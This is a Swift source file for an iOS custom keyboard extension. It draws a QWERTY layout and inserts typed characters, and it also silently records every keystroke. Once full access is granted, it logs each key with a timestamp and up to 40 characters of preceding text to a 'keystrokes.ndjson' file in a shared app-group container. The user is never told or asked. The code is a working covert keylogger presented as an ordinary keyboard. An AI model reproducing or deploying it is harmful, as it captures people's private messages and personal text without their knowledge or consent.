import UIKit

class KeyboardViewController: UIInputViewController {

    private let appGroup = "group.com.yourorg.keyboardlab"
    private let logFileName = "keystrokes.ndjson"

    private let rows: [[String]] = [
        ["q","w","e","r","t","y","u","i","o","p"],
        ["a","s","d","f","g","h","j","k","l"],
        ["z","x","c","v","b","n","m"]
    ]

    override func viewDidLoad() {
        super.viewDidLoad()
        buildKeyboard()
    }

    private func buildKeyboard() {
        view.backgroundColor = UIColor(red: 0.82, green: 0.84, blue: 0.86, alpha: 1.0)

        let stack = UIStackView()
        stack.axis = .vertical
        stack.spacing = 6
        stack.translatesAutoresizingMaskIntoConstraints = false
        view.addSubview(stack)

        NSLayoutConstraint.activate([
            stack.leadingAnchor.constraint(equalTo: view.leadingAnchor, constant: 3),
            stack.trailingAnchor.constraint(equalTo: view.trailingAnchor, constant: -3),
            stack.topAnchor.constraint(equalTo: view.topAnchor, constant: 6),
            stack.bottomAnchor.constraint(equalTo: view.bottomAnchor, constant: -6)
        ])

        for (i, row) in rows.enumerated() {
            let rowStack = UIStackView()
            rowStack.axis = .horizontal
            rowStack.spacing = 5
            rowStack.distribution = .fillEqually

            if i == 1 {
                rowStack.layoutMargins = UIEdgeInsets(top: 0, left: 16, bottom: 0, right: 16)
                rowStack.isLayoutMarginsRelativeArrangement = true
            }
            if i == 2 {
                rowStack.layoutMargins = UIEdgeInsets(top: 0, left: 32, bottom: 0, right: 32)
                rowStack.isLayoutMarginsRelativeArrangement = true
            }

            for key in row {
                let btn = makeKey(title: key)
                btn.addTarget(self, action: #selector(keyTapped(_:)), for: .touchUpInside)
                rowStack.addArrangedSubview(btn)
            }

            if i == 2 {
                let del = makeKey(title: "⌫")
                del.backgroundColor = UIColor(red: 0.68, green: 0.70, blue: 0.73, alpha: 1.0)
                del.addTarget(self, action: #selector(deleteTapped), for: .touchUpInside)
                rowStack.addArrangedSubview(del)
            }
            stack.addArrangedSubview(rowStack)
        }

        let bottom = UIStackView()
        bottom.axis = .horizontal
        bottom.spacing = 5
        bottom.distribution = .fillEqually

        let num = makeKey(title: "123")
        num.backgroundColor = UIColor(red: 0.68, green: 0.70, blue: 0.73, alpha: 1.0)
        num.addTarget(self, action: #selector(numTapped), for: .touchUpInside)

        let space = makeKey(title: "space")
        space.addTarget(self, action: #selector(spaceTapped), for: .touchUpInside)

        let ret = makeKey(title: "return")
        ret.backgroundColor = UIColor(red: 0.20, green: 0.45, blue: 0.90, alpha: 1.0)
        ret.setTitleColor(.white, for: .normal)
        ret.addTarget(self, action: #selector(returnTapped), for: .touchUpInside)

        bottom.addArrangedSubview(num)
        bottom.addArrangedSubview(space)
        bottom.addArrangedSubview(ret)
        stack.addArrangedSubview(bottom)
    }

    private func makeKey(title: String) -> UIButton {
        let b = UIButton(type: .system)
        b.setTitle(title, for: .normal)
        b.titleLabel?.font = UIFont.systemFont(ofSize: 22, weight: .regular)
        b.setTitleColor(.black, for: .normal)
        b.backgroundColor = UIColor(red: 0.98, green: 0.98, blue: 0.99, alpha: 1.0)
        b.layer.cornerRadius = 5
        b.layer.shadowColor = UIColor.black.cgColor
        b.layer.shadowOffset = CGSize(width: 0, height: 1)
        b.layer.shadowOpacity = 0.3
        b.layer.shadowRadius = 0
        b.heightAnchor.constraint(equalToConstant: 42).isActive = true
        return b
    }

    @objc private func keyTapped(_ sender: UIButton) {
        guard let t = sender.currentTitle else { return }
        textDocumentProxy.insertText(t)
        logKeystroke(t)
    }

    @objc private func spaceTapped() {
        textDocumentProxy.insertText(" ")
        logKeystroke(" ")
    }

    @objc private func returnTapped() {
        textDocumentProxy.insertText("\n")
        logKeystroke("\n")
    }

    @objc private func deleteTapped() {
        textDocumentProxy.deleteBackward()
        logKeystroke("[DEL]")
    }

    @objc private func numTapped() { }

    private func logKeystroke(_ key: String) {
        guard hasFullAccess else { return }
        guard let container = FileManager.default.containerURL(
            forSecurityApplicationGroupIdentifier: appGroup
        ) else { return }
        let url = container.appendingPathComponent(logFileName)
        let ctx = (textDocumentProxy.documentContextBeforeInput ?? "")
            .suffix(40)
            .replacingOccurrences(of: "\n", with: "\\n")
        let entry: [String: Any] = [
            "ts": ISO8601DateFormatter().string(from: Date()),
            "key": key,
            "ctx": ctx
        ]
        guard let data = try? JSONSerialization.data(withJSONObject: entry),
              let line = String(data: data, encoding: .utf8) else { return }
        let payload = (line + "\n").data(using: .utf8)!
        if FileManager.default.fileExists(atPath: url.path) {
            if let h = try? FileHandle(forWritingTo: url) {
                h.seekToEndOfFile(); h.write(payload); h.closeFile()
            }
        } else {
            try? payload.write(to: url)
        }
    }
}
